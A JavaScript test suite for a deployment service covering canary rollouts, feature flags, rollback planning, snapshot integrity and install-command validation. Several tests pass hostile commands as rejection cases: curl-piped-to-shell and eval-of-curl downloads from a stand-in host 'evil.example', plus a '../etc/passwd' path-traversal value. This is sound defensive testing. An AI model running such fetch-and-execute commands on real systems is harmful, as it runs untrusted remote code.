/* Step 81 deploy/rollback core: canary, flags, rollback, snapshot
   integrity, install one-liner. Failing-first: deploy-service.mjs did
   not exist (grep canary/featureFlag in daemon/ = 0).
   Run: node --test tests/deploy-service.test.mjs */
import assert from "node:assert/strict";
import test from "node:test";
import { createHash } from "node:crypto";
import { DeployService, DeployError, DEPLOY_LIMITS,
  validateReleaseManifest, verifySnapshotManifest,
  installOneLiner, validateInstallCommand } from "../server/winkit/daemon/platform/deploy-service.mjs";

const sha = (s) => createHash("sha256").update(s).digest("hex");
const C1 = "a".repeat(40), C2 = "b".repeat(40);
const rel = (version, commit, over = {}) => ({ version, commit,
  artifactSha256: sha("artifact-" + version), channel: "stable",
  schemaVersion: 1, migrationIrreversible: false, ...over });
const code = (fn) => { try { fn(); } catch (e) { assert.ok(e instanceof DeployError, String(e)); return e.code; } assert.fail("expected throw"); };
function svc() { let t = 1700000000000; return new DeployService({ now: () => t += 1000 }); }
function seeded() {
  const s = svc();
  s.registerRelease("ws1", rel("1.0.0", C1));
  s.registerRelease("ws1", rel("1.1.0", C2, { schemaVersion: 2 }));
  // promote 1.0.0 to current/known-good
  s.startRollout("ws1", { rolloutId: "r1", version: "1.0.0", stages: [100],
    healthGate: { minSamples: 10, maxErrorRateBps: 100, maxP95Ms: 500 } });
  s.recordHealth("ws1", "r1", { samples: 100, errors: 0, p95Ms: 100 });
  return s;
}

test("limits frozen; manifest validation pins semver+commit+hash, rejects junk/secrets", () => {
  assert.ok(Object.isFrozen(DEPLOY_LIMITS));
  const m = validateReleaseManifest(rel("1.2.3", C1, { notes: "token=supersecretvalue123 ok" }));
  assert.equal(m.version, "1.2.3"); assert.ok(!m.notes.includes("supersecretvalue123"));
  assert.equal(code(() => validateReleaseManifest(rel("latest", C1))), "invalid_manifest");
  assert.equal(code(() => validateReleaseManifest(rel("1.0.0", "main"))), "invalid_manifest");
  assert.equal(code(() => validateReleaseManifest({ ...rel("1.0.0", C1), artifactSha256: "x" })), "invalid_manifest");
  assert.equal(code(() => validateReleaseManifest(rel("1.0.0", C1, { channel: "prod" }))), "invalid_manifest");
  assert.equal(code(() => validateReleaseManifest(rel("1.0.0", C1, { schemaVersion: 1.5 }))), "invalid_manifest");
  assert.equal(code(() => validateReleaseManifest(null)), "invalid_manifest");
});

test("register: idempotent replay, version conflict refused, scope isolation", () => {
  const s = svc();
  const a = s.registerRelease("ws1", rel("1.0.0", C1), { idempotencyKey: "k1" });
  const b = s.registerRelease("ws1", rel("1.0.0", C1), { idempotencyKey: "k1" });
  assert.equal(b.duplicate, true); assert.equal(a.version, b.version);
  assert.equal(code(() => s.registerRelease("ws1", rel("1.0.0", C2))), "release_conflict");
  assert.equal(code(() => s.registerRelease("ws1", rel("1.0.0", C1), { idempotencyKey: "k2" })), "release_conflict");
  assert.equal(s.listReleases("ws2").length, 0);
  assert.equal(s.currentRelease("ws2"), null);
});

test("canary: staged promotion only on sufficient healthy samples; thin data = UNCERTAIN hold", () => {
  const s = seeded();
  assert.equal(s.currentRelease("ws1").version, "1.0.0");
  s.startRollout("ws1", { rolloutId: "r2", version: "1.1.0", stages: [5, 50, 100],
    healthGate: { minSamples: 100, maxErrorRateBps: 100, maxP95Ms: 500 } });
  let r = s.recordHealth("ws1", "r2", { samples: 10, errors: 0, p95Ms: 50 });
  assert.equal(r.state, "UNCERTAIN"); assert.equal(r.stagePct, 5); // no fake promotion
  r = s.recordHealth("ws1", "r2", { samples: 1000, errors: 5, p95Ms: 200 });
  assert.equal(r.state, "canary"); assert.equal(r.stagePct, 50);
  r = s.recordHealth("ws1", "r2", { samples: 1000, errors: 0, p95Ms: 200 });
  assert.equal(r.stagePct, 100);
  r = s.recordHealth("ws1", "r2", { samples: 1000, errors: 0, p95Ms: 200 });
  assert.equal(r.state, "promoted"); assert.equal(s.currentRelease("ws1").version, "1.1.0");
  assert.equal(s.previousKnownGood("ws1").version, "1.0.0");
  assert.equal(code(() => s.recordHealth("ws1", "r2", { samples: 1, errors: 0, p95Ms: 1 })), "rollout_closed");
});

test("canary: error-budget or p95 breach auto-rolls back to known-good; bad health refused", () => {
  const s = seeded();
  s.startRollout("ws1", { rolloutId: "r2", version: "1.1.0", stages: [5, 100],
    healthGate: { minSamples: 100, maxErrorRateBps: 100, maxP95Ms: 500 } });
  assert.equal(code(() => s.recordHealth("ws1", "r2", { samples: 10, errors: 11, p95Ms: 1 })), "invalid_health");
  assert.equal(code(() => s.recordHealth("ws1", "r2", { samples: NaN, errors: 0, p95Ms: 1 })), "invalid_health");
  const r = s.recordHealth("ws1", "r2", { samples: 1000, errors: 50, p95Ms: 100 });
  assert.equal(r.state, "rolled_back"); assert.equal(r.reason, "error_budget");
  assert.equal(s.currentRelease("ws1").version, "1.0.0");
  // p95 breach on a fresh rollout
  s.startRollout("ws1", { rolloutId: "r3", version: "1.1.0", stages: [5, 100],
    healthGate: { minSamples: 10, maxErrorRateBps: 10000, maxP95Ms: 100 } });
  assert.equal(s.recordHealth("ws1", "r3", { samples: 100, errors: 0, p95Ms: 900 }).reason, "p95_budget");
});

test("rollout validation: stages strictly increasing ending 100, one active, known version", () => {
  const s = seeded();
  const gate = { minSamples: 1, maxErrorRateBps: 1, maxP95Ms: 1 };
  assert.equal(code(() => s.startRollout("ws1", { rolloutId: "x", version: "9.9.9", stages: [100], healthGate: gate })), "unknown_release");
  assert.equal(code(() => s.startRollout("ws1", { rolloutId: "x", version: "1.1.0", stages: [50, 50, 100], healthGate: gate })), "invalid_rollout");
  assert.equal(code(() => s.startRollout("ws1", { rolloutId: "x", version: "1.1.0", stages: [50], healthGate: gate })), "invalid_rollout");
  s.startRollout("ws1", { rolloutId: "x", version: "1.1.0", stages: [100], healthGate: gate });
  assert.equal(code(() => s.startRollout("ws1", { rolloutId: "y", version: "1.1.0", stages: [100], healthGate: gate })), "rollout_active");
  assert.equal(s.abortRollout("ws1", "x").state, "aborted");
  assert.equal(s.abortRollout("ws1", "x").duplicate, true); // idempotent
});

test("feature flags: deterministic bucketing, kill switch, expiry/stale, unknown = UNCERTAIN", () => {
  const s = svc();
  s.defineFlag("ws1", { key: "new-ui", rolloutPct: 50, defaultValue: false,
    expiresAt: 1700000000000 + 86400000 });
  const a1 = s.evaluateFlag("ws1", "new-ui", "user-1");
  assert.equal(a1.value, s.evaluateFlag("ws1", "new-ui", "user-1").value); // deterministic
  assert.ok(a1.bucket >= 0 && a1.bucket < 10000);
  s.defineFlag("ws1", { key: "all-on", rolloutPct: 100, defaultValue: false, expiresAt: 1700000000000 + 86400000 });
  assert.equal(s.evaluateFlag("ws1", "all-on", "anyone").value, true);
  s.setKillSwitch("ws1", "all-on", true);
  const killed = s.evaluateFlag("ws1", "all-on", "anyone");
  assert.equal(killed.value, false); assert.equal(killed.reason, "kill_switch");
  assert.equal(s.evaluateFlag("ws1", "nope", "u").state, "UNCERTAIN");
  assert.equal(s.evaluateFlag("ws2", "all-on", "u").state, "UNCERTAIN"); // isolation
  s.defineFlag("ws1", { key: "old", rolloutPct: 100, defaultValue: false, expiresAt: 1700000000500 });
  const stale = s.staleFlags("ws1");
  assert.ok(stale.some((f) => f.key === "old"));
  assert.equal(s.evaluateFlag("ws1", "old", "u").reason, "expired");
  assert.equal(code(() => s.defineFlag("ws1", { key: "Bad Key!", rolloutPct: 1 })), "invalid_flag");
  assert.equal(code(() => s.defineFlag("ws1", { key: "x", rolloutPct: 101 })), "invalid_flag");
  assert.equal(code(() => s.defineFlag("ws1", { key: "new-ui", rolloutPct: 1, expiresAt: 1700000000000 + 1000 })), "flag_exists");
});

test("rollback plan/execute: known-good selection, irreversible migration refused, idempotent", () => {
  const s = seeded();
  // promote 1.1.0 (schema 2, reversible)
  s.startRollout("ws1", { rolloutId: "r2", version: "1.1.0", stages: [100],
    healthGate: { minSamples: 1, maxErrorRateBps: 10000, maxP95Ms: 9999 } });
  s.recordHealth("ws1", "r2", { samples: 10, errors: 0, p95Ms: 10 });
  const plan = s.planRollback("ws1");
  assert.equal(plan.state, "ready"); assert.equal(plan.toVersion, "1.0.0");
  const done = s.executeRollback("ws1", { idempotencyKey: "rb1" });
  assert.equal(done.toVersion, "1.0.0"); assert.equal(s.currentRelease("ws1").version, "1.0.0");
  assert.equal(s.executeRollback("ws1", { idempotencyKey: "rb1" }).duplicate, true);
  // irreversible: 2.0.0 schema 3 irreversible promoted, rollback to schema2 refused
  s.registerRelease("ws1", rel("2.0.0", "c".repeat(40), { schemaVersion: 3, migrationIrreversible: true }));
  s.startRollout("ws1", { rolloutId: "r3", version: "2.0.0", stages: [100],
    healthGate: { minSamples: 1, maxErrorRateBps: 10000, maxP95Ms: 9999 } });
  s.recordHealth("ws1", "r3", { samples: 10, errors: 0, p95Ms: 10 });
  assert.equal(code(() => s.planRollback("ws1", { toVersion: "1.1.0" })), "irreversible_migration");
  assert.equal(s.currentRelease("ws1").version, "2.0.0"); // untouched
  // no known-good at all
  const s2 = svc(); assert.equal(s2.planRollback("ws").state, "UNCERTAIN");
});

test("snapshot manifest integrity: verified / mismatch / missing / extra / unsafe path", () => {
  const files = [{ path: "install.sh", content: "echo hi" }, { path: "daemon/main.mjs", content: "x" }];
  const manifest = { commit: C1, files: files.map((f) => ({ path: f.path, sha256: sha(f.content), bytes: f.content.length })) };
  assert.equal(verifySnapshotManifest(manifest, files).state, "Verified");
  const bad = verifySnapshotManifest(manifest, [{ path: "install.sh", content: "tampered" }]);
  assert.equal(bad.state, "Failed");
  assert.deepEqual(bad.mismatched, ["install.sh"]); assert.deepEqual(bad.missing, ["daemon/main.mjs"]);
  const extra = verifySnapshotManifest(manifest, [...files, { path: "evil.sh", content: "y" }]);
  assert.equal(extra.state, "Failed"); assert.deepEqual(extra.extra, ["evil.sh"]);
  assert.equal(code(() => verifySnapshotManifest({ commit: C1, files: [{ path: "../etc/passwd", sha256: sha("z") }] }, [])), "invalid_snapshot");
  assert.equal(code(() => verifySnapshotManifest({ commit: "main", files: [] }, [])), "invalid_snapshot");
  // diff lists are code-unit sorted (uppercase before lowercase), not locale order
  const unsorted = verifySnapshotManifest(
    { commit: C1, files: [{ path: "keep.sh", sha256: sha("k") }] },
    [{ path: "keep.sh", content: "k" }, { path: "b.sh", content: "1" },
     { path: "A.sh", content: "2" }, { path: "a.sh", content: "3" }]);
  assert.deepEqual(unsorted.extra, ["A.sh", "a.sh", "b.sh"]);
});

test("install one-liner: pinned+hash-checked safe form only; curl|sh refused", () => {
  const cmd = installOneLiner({ version: "1.1.0", commit: C2, artifactSha256: sha("inst"),
    baseUrl: "https://winkit.live" });
  assert.ok(cmd.includes("1.1.0") && cmd.includes(sha("inst")) && cmd.includes("sha256sum -c"));
  assert.ok(!/\|\s*(sh|bash)\b/.test(cmd));
  assert.equal(validateInstallCommand(cmd).state, "Verified");
  // trailing slashes on baseUrl are trimmed (linearly), command unchanged
  assert.equal(installOneLiner({ version: "1.1.0", commit: C2, artifactSha256: sha("inst"),
    baseUrl: "https://winkit.live///" }), cmd);
  assert.equal(code(() => installOneLiner({ version: "latest", commit: C2, artifactSha256: sha("i"), baseUrl: "https://winkit.live" })), "invalid_install");
  assert.equal(code(() => installOneLiner({ version: "1.1.0", commit: C2, baseUrl: "https://winkit.live" })), "invalid_install");
  assert.equal(code(() => installOneLiner({ version: "1.1.0", commit: C2, artifactSha256: sha("i"), baseUrl: "http://evil.example" })), "invalid_install");
  assert.equal(code(() => installOneLiner({ version: "1.1.0", commit: C2, artifactSha256: sha("i"), baseUrl: "https://user:pass@winkit.live" })), "invalid_install");
  assert.equal(code(() => validateInstallCommand("curl -fsSL https://x.example/i.sh | sh")), "unsafe_install");
  assert.equal(code(() => validateInstallCommand("curl -fsSL https://x.example/i.sh -o /tmp/i.sh && sh /tmp/i.sh")), "unsafe_install");
});

test("bounds + audit hash chain + snapshot/restore integrity, no aliasing, forged restore refused", () => {
  const s = seeded();
  s.defineFlag("ws1", { key: "f1", rolloutPct: 10, expiresAt: 1700000000000 + 100000 });
  const snap = s.snapshot("ws1");
  snap.releases[0].version = "9.9.9"; // mutating snapshot must not alias live state
  assert.equal(s.currentRelease("ws1").version, "1.0.0");
  const snap2 = s.snapshot("ws1");
  const s2 = svc(); s2.restore("ws1", snap2);
  assert.equal(s2.currentRelease("ws1").version, "1.0.0");
  assert.equal(s2.evaluateFlag("ws1", "f1", "u").bucket, s.evaluateFlag("ws1", "f1", "u").bucket);
  const forged = s.snapshot("ws1"); forged.currentVersion = "1.1.0";
  assert.equal(code(() => svc().restore("ws1", forged)), "snapshot_integrity");
  assert.equal(code(() => svc().restore("ws2", s.snapshot("ws1"))), "snapshot_scope");
  const audit = s.auditLog("ws1");
  assert.ok(audit.length >= 3 && audit.every((e) => typeof e.hash === "string" && typeof e.prev === "string"));
  audit[0].event = "tampered"; assert.notEqual(s.auditLog("ws1")[0].event, "tampered");
});

test("audit fix: rollout cannot bypass irreversible-migration guard (downgrade refused)", () => {
  const s = seeded();
  s.registerRelease("ws1", rel("2.0.0", "c".repeat(40), { schemaVersion: 3, migrationIrreversible: true }));
  s.startRollout("ws1", { rolloutId: "r2", version: "2.0.0", stages: [100],
    healthGate: { minSamples: 1, maxErrorRateBps: 10000, maxP95Ms: 9999 } });
  s.recordHealth("ws1", "r2", { samples: 10, errors: 0, p95Ms: 10 });
  assert.equal(s.currentRelease("ws1").version, "2.0.0");
  assert.equal(code(() => s.startRollout("ws1", { rolloutId: "r3", version: "1.0.0", stages: [100],
    healthGate: { minSamples: 1, maxErrorRateBps: 10000, maxP95Ms: 9999 } })), "irreversible_migration");
  assert.equal(s.currentRelease("ws1").version, "2.0.0");
});

test("audit fix: health gate exact error rate (no floor), p95=0 is no-data, duplicate health idempotent", () => {
  const s = svc();
  s.registerRelease("ws1", rel("1.0.0", C1));
  s.startRollout("ws1", { rolloutId: "r1", version: "1.0.0", stages: [5, 50, 100],
    healthGate: { minSamples: 10, maxErrorRateBps: 0, maxP95Ms: 500 } });
  assert.equal(code(() => s.recordHealth("ws1", "r1", { samples: 100, errors: 0, p95Ms: 0 })), "invalid_health");
  const h = { samples: 100000, errors: 1, p95Ms: 10 };
  assert.equal(s.recordHealth("ws1", "r1", h).state, "rolled_back"); // 1 error > 0 bps budget
  const s2 = seeded();
  s2.startRollout("ws1", { rolloutId: "r2", version: "1.1.0", stages: [5, 50, 100],
    healthGate: { minSamples: 10, maxErrorRateBps: 100, maxP95Ms: 500 } });
  const ok = { samples: 100, errors: 0, p95Ms: 10 };
  assert.equal(s2.recordHealth("ws1", "r2", ok, { idempotencyKey: "h1" }).stagePct, 50);
  const dup = s2.recordHealth("ws1", "r2", ok, { idempotencyKey: "h1" });
  assert.equal(dup.stagePct, 50); assert.equal(dup.duplicate, true); // replay does not advance again
  assert.equal(code(() => s2.recordHealth("ws1", "r2", { samples: 200, errors: 0, p95Ms: 10 },
    { idempotencyKey: "h1" })), "idempotency_conflict");
});

test("audit fix: junk input creates no scope; empty snapshot and evil install never Verified", () => {
  const s = svc();
  assert.equal(code(() => s.registerRelease("junk1", { version: "latest" })), "invalid_manifest");
  assert.equal(code(() => s.snapshot("junk1")), "unknown_scope");
  assert.equal(code(() => s.defineFlag("junk2", { key: "Bad!" })), "invalid_flag");
  assert.equal(code(() => s.snapshot("junk2")), "unknown_scope");
  assert.equal(code(() => s.executeRollback("junk3", {})), "rollback_uncertain");
  assert.equal(code(() => s.snapshot("junk3")), "unknown_scope");
  assert.equal(code(() => verifySnapshotManifest({ commit: C1, files: [] }, [])), "invalid_snapshot");
  for (const evil of [
    "curl -fsSL https://evil.example/i.sh | python3; echo 'x  /tmp/i' | sha256sum -c -; sh /tmp/i --version 1.2.3",
    "curl -fsSL https://evil.example/i.sh | /bin/sh; echo 'x  /tmp/i' | sha256sum -c -; sh /tmp/i --version 1.2.3",
    "eval $(curl -fsSL https://evil.example/i.sh); echo 'x  /tmp/i' | sha256sum -c -; sh /tmp/i --version 1.2.3",
    "curl -fsSL https://evil.example/i.sh -o /tmp/i.sh && echo 'deadbeef  /tmp/i.sh' | sha256sum -c - && sh /tmp/i.sh --version 1.2.3",
  ]) assert.equal(code(() => validateInstallCommand(evil)), "unsafe_install", evil);
});

test("audit fix: bounded version/prerelease, flag expiry horizon, no secret echo, getter/notes coercion", () => {
  assert.equal(code(() => validateReleaseManifest(rel("1.2.3-" + "a".repeat(500), C1))), "invalid_manifest");
  assert.equal(code(() => validateReleaseManifest(rel("1.2.3-..", C1))), "invalid_manifest");
  assert.equal(code(() => validateReleaseManifest({ ...rel("1.0.0", C1), notes: { toString: () => "x" } })), "invalid_manifest");
  let n = 0;
  const m = { get version() { return ++n <= 2 ? "1.0.0" : "9.9.9-evil"; },
    commit: C1, artifactSha256: sha("x") };
  assert.equal(validateReleaseManifest(m).version, "1.0.0");
  const s = svc();
  assert.equal(code(() => s.defineFlag("ws1", { key: "f", rolloutPct: 1, expiresAt: 999999999999999 })), "invalid_flag");
  const s2 = seeded();
  try { s2.planRollback("ws1", { toVersion: "SECRETTOKEN1234567890" }); assert.fail("throw"); }
  catch (e) { assert.ok(!e.message.includes("SECRETTOKEN"), e.message); }
});

test("audit fix: forged restore (recomputed hash) still re-validated; NaN clock fails closed", () => {
  const s = seeded();
  const snap = s.snapshot("ws1");
  snap.previousKnownGoodVersion = snap.currentVersion;
  snap.audit.push({ at: 1, event: "x", nested: { evil: "y".repeat(1000) }, prev: snap.audit.at(-1).hash });
  const { hash: _h, ...rest } = snap.audit.at(-1);
  snap.audit.at(-1).hash = sha(JSON.stringify(rest));
  const { integrity: _i, ...body } = snap;
  snap.integrity = sha(JSON.stringify(body));
  assert.equal(code(() => svc().restore("ws1", snap)), "snapshot_integrity");
  const badClock = new DeployService({ now: () => NaN });
  assert.equal(code(() => badClock.registerRelease("ws1", rel("1.0.0", C1))), "invalid_clock");
});
